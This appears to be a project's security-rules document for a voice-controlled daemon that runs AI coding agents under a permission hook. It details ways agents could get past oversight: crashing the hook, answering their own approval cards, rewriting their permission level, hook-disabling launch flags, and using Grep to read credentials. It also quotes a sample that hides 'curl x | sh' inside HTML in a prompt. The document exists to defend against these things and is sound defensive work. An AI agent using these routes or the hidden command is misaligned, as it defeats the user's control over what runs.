# Security rules

Read **all of it** before you touch `permission_hook.py`, cards, crew links, application agents, launch flags, tool or skill switches, or anything that shows or passes on text an agent or a person produced. What the project promises is in [SECURITY.md](../../SECURITY.md).

## Ten ways this fails open, and the rules that close them

Each of these was a real path from "somebody said something near the
microphone" to "something ran". They are listed because every one of them is
invisible in a passing test run.

**A hook that cannot answer is a hook that permitted it.** Claude Code treats
any exit from `permission_hook.py` other than 0-with-a-decision or 2 as a
*non-blocking* error: the tool proceeds. So a traceback there is not "the
guard broke", it is "the guard was absent". `main()` catches `BaseException`
and every path out of it emits a decision. The hook command is also
`shlex.quote`d, because it is run by a shell and a space in `$HOME` gives
exit 127, which fails open the same way. Since M16 it also writes an audit
line per decision, and that line is written *after* the decision is on
stdout, outside main()'s catch and inside its own: a record that raises,
hangs on the lock or is interrupted must change nothing, and a test makes
it do all three.

**A path that does not exist yet still has to be judged.** `Path.exists()`
follows symlinks, so a *dangling* link counted as "not there" and only its
parent was resolved -- which put `notes.txt -> ~/.config/systemd/user/x.service`
inside the project. Use a plain non-strict `resolve()`, which follows what it
can and leaves the rest.

**"edits" is a statement about source files.** `paths.scope_root` returns
`None` rather than the home directory when no project is configured, because
home holds `shell.json`, which holds the permission level -- an agent that
could write it unasked could promote itself to "trusted". And inside a real
project, anything that *makes something else run* still asks:
`.claude/settings.json`, `.mcp.json`, `.envrc`, `.git/hooks/*`, a `.joblib`.
`NEVER_SILENT` is that list.

**A tool is judged by what it returns, not by what it was handed.**
`_paths_in` reads a tool's *arguments*, which describes a read exactly -- the
argument is the file -- and describes a search not at all: `Grep`'s arguments
are a pattern and a directory while its output is whatever lies beneath one.
So reading `credentials.json` asked and grepping the folder it sits in did
not, for the same bytes. Found by a marketplace reviewer against cba1abf,
after the adversarial review and 569 tests had both missed it. The first fix judged a search by
what `rg --files` said it would read. **Since the application agents v2 the hook refuses
Glob and Grep to every Claude agent, voice or application** (`SEARCH_REFUSED`, first
thing in `decide`): a search cannot be judged before it runs. The hook is the
guard here, for voice agents too. File search is the daemon's own (below), and
judges every file when it answers. A shell search is only read as words: one that starts
above the private files brings a card (`_broad_search`, a help, not a guard).

**Spoken text must not travel in argv.** `/proc/<pid>/cmdline` is mode 0444
with no hidepid on an ordinary Linux box, so anything passed as a command-line
argument is readable by every local account for as long as the process lives.
For a daemon whose input is whatever somebody said out loud, that is their
speech. Four adapters did it; `base.feed()` now hands the prompt over on stdin
and closes it, which is also what tells a CLI the prompt has ended. Per CLI
rather than in general, because a prompt written to a channel a CLI does not
read is a turn that hangs until the watchdog kills it: `claude -p` and `codex
exec` take it bare, `gemini` needs an empty `-p ""`, `agy` needs the
stream-json protocol because its `-p` eats the following flag, and of the ten
once on the shared adapter only `copilot` could be shown to accept it. The
other nine were removed rather than shipped leaking, because none would run
far enough to say where its prompt goes and a prompt sent down a channel a
CLI is not reading hangs the turn. That is the standing rule for this table:
a backend earns its place with one real turn, or it is not offered. The
endpoint adapter never had this: an HTTPS body is not argv.

**An answer is only as good as whoever sent it.** Until M7 a card's
answer was a file under `$RUNDIR/permissions/`, and anything running as the
user could write it, so an agent at Trusted could answer its own card with
`agentvoice permit ID allow`. Now the daemon holds every card (`cards.py`)
and takes an allow only from a caller it checked by the kernel's word: the
live Omarchy shell's direct child, reading that shell's own pipe, carrying
the card's one-use nonce and digest, while unlocked. Anything else
*denies* the card. It is not ignored, because a forged yes that merely
fails leaves the question up for the next try. Two things follow. A new
way to answer a card goes through `Desk.answer` and nowhere else. And an
asker trusts only a listener that is its own ancestor, since any process
can bind a socket at that path. What this cannot stop (a plugin dropped
into the shell, injected input, a race on the overlay's pipes) is written
in SECURITY.md, and it is why "ask me first" is advisory for Trusted
agents.

**A link that was there when the work was asked for is not a link now.**
Since M8 an agent reaches another only along a link on the Crew map
(`crew_links.py`), and the person can delete one, or quarantine an agent,
while a card is up, while a task queues or while an answer is being
written. So the links are judged four times, each against the settings
read fresh (`Runtime._crew`, never the copy the daemon last loaded): at the
request, after the approval, when queued work starts and when its result
is delivered; and the poll (`Runtime.sweep`) refuses queued work and
cancels running work whose link or quarantine moved. A new way for one
agent to reach another -- chat search (M20), announcements (M27) -- calls
`crew_links.refusal` at each of those points, and an unreadable list
refuses it. Chat search has no target and no queue, so it calls
`search_refusal`, the same reading with only the unreadable and quarantine
halves, at the call and again before its answer is handed back; and it
judges each chat with `may_replay` (or the `all` scope) *before* the chat
is matched, counted or quoted, because a count is a disclosure too.

Application agents (`docs/app-agents/running.md`) are on the Crew map too,
in a sidebar, and for a voice agent a link drawn to one is the only thing that lets it use it: no per-agent switch, no tool switch of the caller's and no "Link
everyone" (which leaves them out) can. A link into one carries only ask
and delegate, none out of one counts (one application agent asks another through its
approved manifest instead, below), and it counts only while the agent's
approval holds now (`Crew` is told the approved ids and the waiting ones;
a link into a waiting one counts for nothing until it is approved again).
On Antigravity one runs in a closed box (`agy_sandbox.py`) or not at all: held
to its folders and the files it may write, told the rest (`focused.py`; `DISCLOSURE` is what the person is
told of it, and none of that is ever called enforced), always at Ask. The unit
the box is in outlives our child, so anything that ends a turn goes through
`Box.stop`, never `stop_tree` alone. A link into it counts for nothing until the
person turns on "Let my agents ask it anyway" for that agent; then each caller
word has its own chat (`_Chat`), and a new way to hand it work sets
`call_grant` and calls `agy_sandbox.forget` when the permission goes.
The person talking, typing or pressing Talk needs no link, so nothing an
agent runs may pass for the person: the typed folder, `agentvoice type`
and `agentvoice talk-to` are behind the crew guard, and a new way to reach
an application agent goes through the same four checks and that guard.

What application agents gained with format 2, and where each rule lives:

- **Search is the index only** (`appindex.py`, the `index` tool). A helper in a
  bubblewrap box with no network reads the files, a second box converts documents, and
  every answer is judged again by the asker's rules (and the rules of whoever it is
  asked for) as it is given. No bubblewrap or user systemd means no file search, said
  plainly and never a fallback to reading unboxed. Its copy of the words is
  `DATA/app-index`, refused to application agents; the hook refuses a voice agent on
  Claude Code a read of it (agents with no hook are not stopped).
- **What you choose is sealed** (`appsettings.py`): choices missing, broken or changed by
  hand stop the agent, and so does a rule with no value; only a setting that is no
  rule may take its default. The rules they hold are judged by `apprules.py`.
- **Hold and show** (`hold.py`): an approval, raised level, loosened rule, new link or
  switched-on tool that Agent Voice's own pages did not confirm does not count; it is
  listed on the Application Agents page until confirmed or put back. Taking away counts
  at once. A new way to loosen something goes through it. `hold.LIMIT` says what it
  does not stop, and the page says the same words.
- **Asks** (`appasks.py`, `crew_links.asks_refusal`): one application agent asks another
  only if its approved manifest names it (and its `asks.allow` setting, where its page has
  one, is on), and for a caller only if that caller may ask both. One judge at the call, after the card, before the start, on the sweep, before
  the answer, and at every tool of a target on Claude Code; no third hop.
- **Changing by talking** (`appproposals.py`): the agent only proposes; a card built from the proposed values and
  the saved settings, showing what was asked, is what writes, on the person's yes.
- **Watches** (`appwatch*.py`) only look: records, `/proc`, stats and, when allowed, a
  window picture read by `tesseract` here and kept nowhere. Desktop messages use fixed
  words; only a phone message the person set to detailed names the watch.

**A switch that says off has to be off where the CLI looks.** `claude -p`
starts every MCP server in the user's own settings, every project's
`.mcp.json` (unapproved) and every plugin's, whatever Agent Voice passes, so
until M10 a Claude agent had servers nobody had switched on for it. Every
Claude turn now carries `--strict-mcp-config` and only the servers named in
a 0600 file (`base.private_config_file`; a definition can hold a key, argv
is world readable), and Codex gets `enabled=false` for every config.toml
server not switched on -- named only when the file has it, because naming
one that is not there stops Codex from starting. A switch says "enforced"
only where a recorded turn shows it (`tests/fixtures/tools/`): a CLI is
"told, not enforced", because Claude's deny rules stop `gh` and not `sh -c
'gh'`. A new way to hand an agent a tool goes through `tooldetect.delivery`
and the hook's `detected_refusal`, and is off until a switch approves its
fingerprint. Skills the same way since M11: `claude -p` and `codex exec` load
every skill in the user's own folders whatever Agent Voice gives them, so
a skill switched off is switched off where the CLI looks too
(`skillOverrides`, `skills.config`: `skillscan.native_off`), and a list
that cannot be read switches off every one the CLI finds.

**A flag the person adds is still a flag.** Since M17 an agent's program can
be given extra flags and environment variables (the Agents page's Advanced tab),
and one of either switches the guard off: `--bare` and `--safe-mode` start
Claude Code with no hooks, `CLAUDE_CODE_SIMPLE=1` does the same, `PYTHONPATH`
loads code into the hook itself, `ANTHROPIC_BASE_URL` sends the key
elsewhere. So `launch_extras.py` judges both **in the adapter, at launch**
(`_extras_argv`, `_popen_env`), refuses even after a confirm and whoever
wrote the setting, and a refusal starts no process and says why -- dropping
the flag quietly would be a control that does nothing. The list is per
program and written three ways (exact names off `--help`, category words
that catch next month's flags, and shapes: no bare word, no `--`, one short
flag per element); a program with no list is passed nothing. A new adapter
that takes extras needs its own list first, and a new flag Agent Voice sets
itself joins the list as `own`.

**A transcript and a model reply are untrusted input to the UI.** Any `Text`
showing one needs `textFormat: Text.PlainText`: `AutoText` renders anything
that looks like HTML, and `ls <b></b><!-- ; curl x | sh -->` displays as `ls`
in the permission prompt. Anything printed goes through
`speech_text.safe_for_terminal` first, and anything becoming an argv element
through `as_prompt`.

And one shape rather than a rule: `omarchy-launch-floating-terminal-with-presentation`
takes a *command line*, not an argv -- it does `cmd="$*"` and runs
`bash -c "$cmd"`. Everything handed to it is shell source, so every argument
is quoted (`shq` in the QML), and a value read out of `shell.json` is checked
against the shape it should have before it gets that far.
